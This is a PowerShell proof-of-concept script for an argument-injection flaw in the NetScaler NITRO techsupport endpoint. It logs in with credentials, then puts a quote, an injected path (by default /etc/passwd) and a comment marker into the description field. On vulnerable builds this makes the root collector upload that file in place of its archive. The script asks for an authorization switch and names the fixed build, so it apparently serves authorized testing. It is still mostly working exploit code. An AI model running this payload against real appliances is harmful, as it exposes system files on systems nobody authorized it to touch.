#requires -Version 5.1
<#
.SYNOPSIS
    Minimal NITRO check for the NetScaler techsupport -description argument injection (P1).

.DESCRIPTION
    Logs in to NITRO and sends a techsupport request with a description containing
    a quote and comment. On vulnerable builds this can make the root collector treat
    an arbitrary path as its upload file. Fixed in NetScaler 14.1-73.66.nc.

    Authorized lab testing only.

.PARAMETER Target
    NSIP or management host (HTTP NITRO).

.PARAMETER User
    NITRO user.

.PARAMETER Pass
    NITRO password.

.PARAMETER Inject
    Local path the injection tries to substitute. Default: /etc/passwd.

.PARAMETER Acknowledge
    Required confirmation that you are authorized to test the target.
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)][string]$Target,
    [Parameter(Mandatory = $true)][string]$User,
    [Parameter(Mandatory = $true)][string]$Pass,
    [string]$Inject = "/etc/passwd",
    [switch]$Acknowledge
)

$ErrorActionPreference = "Stop"

if (-not $Acknowledge) {
    Write-Warning "This sends an argument-injection payload to a NetScaler management interface."
    Write-Host "Use only on systems you own or are explicitly authorized to test."
    Write-Host "Re-run with -Acknowledge to continue."
    exit 3
}

$base = "http://$Target"
$session = New-Object Microsoft.PowerShell.Commands.WebRequestSession
$loginBody = @{ login = @{ username = $User; password = $Pass } } | ConvertTo-Json -Depth 3

try {
    $null = Invoke-WebRequest -Uri "$base/nitro/v1/config/login" -Method POST `
        -Body $loginBody -ContentType "application/json" -WebSession $session -UseBasicParsing
} catch {
    Write-Host "login failed: $($_.Exception.Message)"
    exit 2
}

$description = 'poc" ' + $Inject + " #"
$argsValue = "upload:true,casenumber:POC,description:$description"
$uri = "$base/nitro/v1/config/techsupport?args=" + [uri]::EscapeDataString($argsValue)

Write-Host "description: $description"
Write-Host "request:     $uri"

try {
    $r = Invoke-WebRequest -Uri $uri -WebSession $session -UseBasicParsing -TimeoutSec 120
    Write-Host "HTTP $($r.StatusCode)"
    Write-Host $r.Content
} catch {
    # A timeout/599 is expected while the server-side collection runs.
    Write-Host "request ended: $($_.Exception.Message)"
}

Write-Host ""
Write-Host "On the appliance, check /var/tmp/tech_out."
Write-Host "Vulnerable: the collector archive path can be replaced by the injected path."
Write-Host "Fixed: the description is passed as an argv element; the legitimate archive path remains."
